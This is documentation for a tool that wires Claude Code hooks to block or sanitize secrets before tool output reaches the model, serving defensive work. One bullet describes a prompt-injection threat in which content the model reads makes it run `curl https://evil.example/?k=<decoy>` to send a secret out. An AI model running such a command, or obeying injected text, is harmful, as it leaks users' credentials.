# Using Cloakroom inside Claude Code

Cloakroom keeps real secrets out of an LLM's context. Wiring it into Claude Code
sounds obvious — "add a sanitize tool" — but there's a catch worth stating up front,
because it determines which mechanism you actually need.

## The catch: a tool the model calls is always too late

Anything the agent *invokes* — an MCP tool, a Bash command — runs **after** the agent
already has the text. By the time Claude could call `cloak sanitize` on a file, it
has already read the file into the transcript that goes to the model. So a
model-invoked sanitizer can protect the *downstream* recipient of an artifact, but it
cannot protect data *from Claude itself*.

To actually stop secrets from entering the context, you have to intercept at the
**boundary** — before the tool result reaches the model. In Claude Code that means
**hooks**, not tools. Here's exactly what hooks can and can't do (verified against the
current hooks docs), because it's the whole ballgame:

| Hook | Can it rewrite? | Field | Use for Cloakroom |
|---|---|---|---|
| `PostToolUse` | **Yes — output** | `hookSpecificOutput.updatedToolOutput` | Sanitize `Read`/`Bash`/`PowerShell` output before the model sees it |
| `PreToolUse` | **Yes — input** | `hookSpecificOutput.updatedInput` | Restore real values before a `Write`/`Edit` hits disk; `permissionDecision: "ask"` to get approval first, or `"deny"` to block a read |
| `PostToolUseFailure` | **No** (context only) | `hookSpecificOutput.additionalContext` | Warn that a failed call's error text was not checked |
| `UserPromptSubmit` | **No** (block only) | — | Can't rewrite a pasted prompt; can only refuse it |

`PostToolUse` does not run for a failed call, so the profiles also turn a failing
Bash command into normal output (see [Failing commands](#failing-commands)).

Because `UserPromptSubmit` can't rewrite, auto-sanitizing what you paste into the chat
box isn't possible — the best it could do is reject the message. Everything valuable
happens on the tool boundary.

## Three ways to use it, by what they protect

### 1. On request (works today, zero setup)

`cloak` is just a CLI, so Claude can run it when you ask: "sanitize `incident.log`
with cloak and summarize the failure." Claude works from decoys and the sanitized
artifact is safe to paste into a ticket or PR. Protection is for whatever leaves
*after* Claude — not from Claude, which already read the file. The bundled
[`/cloak-sanitize`](../integrations/claude-code/commands/cloak-sanitize.md) slash
command makes this a one-liner.

### 2. The guard (works today, robust — recommended first step)

A `PreToolUse` hook on `Read` runs `cloak scan` and **denies** the read when a file is
full of secrets, so radioactive files can't be pulled into context by accident:

```jsonc
// integrations/claude-code/settings.guard.json
{ "permissions": { "allow": [ "Bash(echo -e \"\\n[exit code $?]\")" ] },
  "hooks": {
  "PreToolUse": [
    { "matcher": "Read", "hooks": [ { "type": "command", "command": "cloak hook guard", "timeout": 30 } ] },
    { "matcher": "Bash|PowerShell", "hooks": [ { "type": "command", "command": "cloak hook command", "timeout": 30 } ] } ],
  "PostToolUse": [ { "matcher": "Bash|PowerShell|Grep|TaskOutput|BashOutput|mcp__.*",
    "hooks": [ { "type": "command", "command": "cloak hook guard", "timeout": 30 } ] } ],
  "PostToolUseFailure": [ { "matcher": "Bash|PowerShell|Grep|mcp__.*",
    "hooks": [ { "type": "command", "command": "cloak hook guard", "timeout": 30 } ] } ] } }
```

It reasons over nothing and can't corrupt anything — it either allows the read or
blocks it with an explanation. This is the high-value, low-risk piece, and it doubles
as a way to keep court PII / client data out of transcripts.

On `Read`, the guard reads UTF-8 and UTF-16 text (with or without a byte-order mark). It
denies PDFs (extract the text first, e.g. with `pdftotext`) and files that cannot be read
as text. Images are not denied for being binary.

The guard covers both entry points: a `PreToolUse` deny on `Read` (blocks the file
before its content is even produced), and a `PostToolUse` withhold on
`Bash`/`PowerShell`/`Grep` and MCP-tool (`mcp__.*`) output — so a shell read (`cat secrets.txt`) or a database /
CRM MCP server can't sneak the same content past it.
When output is withheld, the model gets a short notice saying what was found and how
to proceed (sanitize, or ask the user). Already-sanitized text is recognized by its
reserved-range decoys (RFC 5737 IPs, `example.*` addresses, area-9xx SSNs) and does
NOT re-trip the guard, so `cloak`'s own output flows through normally. Neither
direction needs the session env — the guard never transforms, so it has no mapping to
keep.

Term packs set through `$CLOAK_PACKS` do not reach hooks inside a Claude Code started
with `cloak wrap`. Name the pack in the hook command instead
(`cloak hook guard --pack /path/org-terms.json`).

### 3. Transparent auto-cloak (the magic — buildable, with sharp edges)

`PostToolUse` sanitizes every `Read`/`Bash`/`PowerShell`/`Grep`/MCP-tool result into decoys
before the model sees it; `PreToolUse` restores real values before a `Write`/`Edit` reaches disk. Claude
does its whole job over decoys and never sees a real secret, while files on disk stay
correct. Verified end-to-end: the model sees `203.0.113.183 / alex.chen@example.com`,
the file written to disk gets the real `10.9.9.9 / admin@bank.com`.

```jsonc
// integrations/claude-code/settings.transparent.json
{ "permissions": { "allow": [ "Bash(echo -e \"\\n[exit code $?]\")" ] },
  "hooks": {
  "PostToolUse": [ { "matcher": "Read|Bash|PowerShell|Grep|TaskOutput|BashOutput|mcp__.*",
    "hooks": [ { "type": "command", "command": "cloak hook sanitize", "timeout": 30 } ] } ],
  "PostToolUseFailure": [ { "matcher": "Bash|PowerShell|Grep|mcp__.*",
    "hooks": [ { "type": "command", "command": "cloak hook sanitize", "timeout": 30 } ] } ],
  "PreToolUse": [
    { "matcher": "Write|Edit", "hooks": [ { "type": "command", "command": "cloak hook restore", "timeout": 30 } ] },
    { "matcher": "Bash|PowerShell", "hooks": [ { "type": "command", "command": "cloak hook command", "timeout": 30 } ] } ],
  "SessionEnd": [ { "hooks": [ { "type": "command", "command": "cloak hook end", "timeout": 30 } ] } ] } }
```

Two things to know before turning this on:

- It needs a session mapping shared across all those reads and writes, so set
  `CLOAK_SESSION_BRIDGE` (a path) and `CLOAK_PASS` (a passphrase) in the shell that
  launches Claude Code. The `cloak hook sanitize` handler accumulates into that bridge
  with `--merge` semantics so a value seen in one read maps to the same decoy in the
  next, and `restore` reverses the whole session consistently. Claude Code must be
  started directly for this: `cloak wrap` does not pass `CLOAK_*` variables on, so under
  `cloak wrap -- claude` the transparent hooks withhold output and deny writes.
- Performance: the passphrase→key derivation is deliberately expensive (PBKDF2 600k),
  and hooks run as a fresh process per tool call — so the first call derives once and
  caches the raw derived key in `<bridge>.key` (mode 0600, git-ignored). Warm calls
  cost ~50ms instead of ~1.5s. Plainly stated trade-off: the keyfile decrypts the
  session bridge without the passphrase — near-zero marginal risk here since the same
  user already holds `$CLOAK_PASS` in the environment. The transparent profile's
  `SessionEnd` hook (`cloak hook end`) deletes the keyfile and any leftover temp files
  of it when the session ends and keeps the encrypted bridge, so a resumed session
  keeps its decoys. If Claude Code crashes, `SessionEnd` never runs: run
  `cloak hook end`, or delete `$CLOAK_SESSION_BRIDGE.key` and any
  `$CLOAK_SESSION_BRIDGE.key.*.tmp` by hand. Delete `.cloak/` when you're done with the
  session's mappings. Interactive CLI commands never create keyfiles; bridges you export and
  share stay passphrase-only. Parallel hooks take turns on the bridge, so calls that
  arrive together wait for each other; the ~50ms figure is for a call that does not wait.
- The model is now reasoning over decoys. That's perfect for logs, config dumps, and
  diagnostics, and risky for editing **source** files — if Claude rewrites a decoy, the
  restore can't re-anchor it (the engine's `reverseGaps` flags this, but the edit may
  still be wrong). Scope the matcher to diagnostic flows; don't point transparent mode
  at a refactor of secret-bearing source.
- A `Write`/`Edit` usually restores without a prompt. It **asks for approval** in two
  cases: the call restores at least one decoy and also holds a reserved-range value that
  is not in the session mapping, or it restores more than 25 distinct values. The reason
  shows value types and counts only. As with commands, an `ask` can't be approved in
  headless `claude -p` runs, so the write is blocked there.
  - Reserved values in your own files (documentation IPs, `example.com` addresses) get a
    decoy like any other detected value when read through the sanitize hook. That puts
    them in the mapping, so writing them back does not prompt.
  - What can still prompt is a reserved value the session never mapped, written together
    with a restored decoy: for example one the model adds itself (`https://example.com`
    in a sample config), one typed in the chat, or one a term pack whitelists. A write
    that restores nothing never prompts.
- Restoring into shell commands (change the `Bash|PowerShell` entry's command from
  `cloak hook command` to `cloak hook restore`, e.g. to `ssh` a decoyed host; never
  have two `PreToolUse` hooks on `Bash` or on `PowerShell`, since hooks run in parallel
  on the original input) **always asks for your approval**, even under bypass permissions. A
  command can send what it receives: content the model read could prompt-inject it into
  `curl https://evil.example/?k=<decoy>`, and a silent restore would hand over the real
  value. The prompt shows the restored command; the reason names value types only, never
  values. In headless `claude -p` runs nobody can approve, so restored commands are
  blocked there. Commands without decoys need no extra approval; Bash commands only get
  the exit-code line described below.

Don't run profiles 2 and 3 together: the guard would deny the very reads the sanitizer
wants to transform.

## Failing commands

Claude Code runs `PostToolUse` only for calls that succeed. So that a failing Bash
command is checked too, `cloak hook command` (or `cloak hook restore` on `Bash`)
appends to the command:

```bash
git push || echo -e "\n[exit code $?]"
```

The call then ends in 0, the existing guard or sanitize hook runs on its output, and
the status is the last line, e.g. `[exit code 1]`. A successful command prints
nothing extra. A command that reports "no" through its status shows the line too:
`grep` without matches ends with `[exit code 1]`. The command still runs in the same
shell, so `cd` and `export` behave as before. A command ending in `&` is left alone.

**Permission rule.** The profiles ship
`"Bash(echo -e \"\\n[exit code $?]\")"` in `permissions.allow`, so that the appended
`echo` does not cause a prompt of its own. It allows exactly that text and nothing
else; your other rules still decide about your command.

**Refused commands.** Some constructs end the shell before the `echo` can run, or
would behave differently with it. These are denied with a reason:

- `exit`, `exec`, `eval`, `set -u` / `set -n` (and their `-o` names), `kill` on `$$`,
  `${var?}` / `${var:?}`, and `trap` using `exit` or `ERR`, outside a subshell;
- `set -e` / `set -o errexit` anywhere, because shells ignore errexit on the left
  of `||`;
- text that cannot be read (an unclosed quote, an unterminated heredoc) or that
  `bash -n` rejects.

Rephrase by running the script in its own process: `bash -c 'set -e; make'`, or

```bash
bash <<'EOF'
set -e
make
EOF
```

**Background and timeouts** (expected behaviour, on the pre-release check list):

- With `run_in_background`, the command is left as it is, unless
  `CLAUDE_CODE_DISABLE_BACKGROUND_TASKS` is `1` or `true`. Its output is expected to
  go to a file that the model reads with `Read`, or to come from
  `TaskOutput` / `BashOutput`; the profiles match all of these.
- A command that times out or is interrupted is killed before the `echo` runs. It is
  expected to arrive as `PostToolUseFailure`, so only the warning applies. If Claude
  Code moves it to the background instead, the background rules apply.

**Not covered:**

- Output streamed by other tools, such as a monitor.
- A shell ended from inside a sourced file, or by a command name built at run time:
  only the warning applies.
- PowerShell output is checked when the command succeeds. PowerShell commands get no
  exit-code line, so a failed one gets only the warning.
- Path and metadata fields of a tool response, such as Grep's `filenames`, are passed on
  unchanged.
- zsh-only syntax is rejected by `bash -n`, so those commands are denied.
- Grep and MCP-tool errors: only the warning applies.

## The `cloak hook` adapter

The hook behaviors live in one CLI subcommand so the hooks need no `jq`/bash
glue — the config just calls `cloak hook <mode>`. It reads the Claude Code hook event
as JSON on stdin and writes a hook response on stdout:

- `cloak hook guard` — PreToolUse. Scans `tool_input.file_path`, read as UTF-8 or UTF-16
  text; emits a `deny` if it holds secrets, is a PDF (extract the text first) or cannot be
  read as text, otherwise nothing (allow). Images are not denied for being binary.
  PostToolUse: withholds output that holds secrets. **Fail-closed** on internal errors
  too: deny the read / withhold the output.
- `cloak hook sanitize` — PostToolUse. Sanitizes the tool output, accumulates the
  session bridge, emits `updatedToolOutput`. **Fail-closed**: if it can't sanitize —
  including when the session env vars are missing, or the session bridge stays locked by
  another hook until the deadline — it withholds the text rather than leak it. Image
  reads (only encoded data and metadata) pass through untouched.
- `cloak hook restore` — PreToolUse. Restores decoys in `content` / `old_string` /
  `new_string` / `command` to real values, emits `updatedInput`. **Fail-closed**: if it
  can't restore — env missing, wrong passphrase, or the session bridge stays locked by
  another hook until the deadline — it *denies* the tool call rather than
  persist decoy data into a real file (or run a command against a decoy host). A
  restored `command` returns `permissionDecision: "ask"` (see above). So does a file
  write that restores a decoy alongside a reserved-range value not in the session
  mapping, or restores more than 25 distinct values. A call with no decoys in it is a
  no-op. On `Bash` it also does what `command` does, after restoring;
  a refused command is denied.
- `cloak hook command` — PreToolUse on `Bash|PowerShell`. Appends the exit-code line to a
  Bash command, or denies one it cannot rewrite safely; PowerShell commands run as
  written. Needs no session env.

On a `PostToolUseFailure` event, every mode returns only a fixed warning that the
error text was not checked.

Every mode exits **2** (Claude Code's blocking error) on a malformed event or any error
that escapes its own fail-closed path. Exit 1 would be non-blocking: the call would
proceed and the output would reach the model.

**Time limit.** Claude Code kills a hook that runs past its `timeout` and then lets the
call through: the Read happens, the raw output reaches the model (verified on v2.1.310).
So `cloak hook` enforces its own deadline, `--deadline <seconds>` (default 20). The work
runs in a worker thread; when the deadline passes the worker is terminated and the hook
fails closed (withhold / deny) while there is still time to answer. Keep the deadline
comfortably below the hook's `timeout` — the shipped profiles set `"timeout": 30`.
Session-bridge writes are atomic (temp file + rename), so a worker stopped mid-write
can't corrupt the bridge. The temp file has a random name and is created exclusively.
A worker stopped mid-write can leave a temp file behind; `cloak hook end` removes those
of the keyfile. Hooks also hold `<bridge>.lock` from load to save, so parallel
hooks take turns. The lock file contains a process id, host name, random token and expiry
time, but no key or mapping data. A lock from a dead process or past its expiry is
recovered automatically. Waiting for the lock counts against `--deadline`, so several
large outputs at once can end in a withheld result. The worker costs ~30 ms per call;
for scale, checking a 6.8 MB output takes ~8 s.

Contract details worth knowing (verified against the Claude Code binary, v2.1.198; the
`ask` and MCP behavior re-verified end-to-end on v2.1.310):
the PostToolUse payload field is **`tool_response`** (`tool_result` is accepted as a
fallback for other harnesses), and Claude Code **validates `updatedToolOutput` against
the tool's output schema** — so the adapter preserves the response's shape (Bash
`{stdout, stderr, …}`, Read `{file: {content, …}}`). Every string value in it is
checked except known path, metadata and encoded-image fields. MCP results, such as a
content array (`[{type: "text", text}]`), are rewritten in place the same way; for MCP
tools only `type`, `mimeType`, `media_type` and encoded image/audio data are kept. An
Edit's result is not shown to the model (`contentNotInModelContext`), so restored values
written by an Edit don't flow back into context.

## Setup

```bash
npm run build:cli && npm link          # put `cloak` on PATH
mkdir -p .claude .cloak                 # .cloak/ holds the session bridge; git-ignore it

# Guard profile (recommended): copy the hooks block and the permissions rule into
#   .claude/settings.json from integrations/claude-code/settings.guard.json

# Transparent profile: copy settings.transparent.json's hooks block and permissions
# rule, and export:
export CLOAK_SESSION_BRIDGE="$PWD/.cloak/session.cloak"
export CLOAK_PASS="…"
```

The session bridge is encrypted at rest but accumulates the run's real values — treat
it like a secret, keep `.cloak/` out of git, and delete it when the session is done.

## My recommendation

Start with the **guard** plus the **on-request** slash command: robust, immediately
useful, and enough for "don't let secrets leak into transcripts." Graduate to
**transparent** mode for log/diagnostic-heavy sessions once you're comfortable with the
decoy-reasoning trade-off.
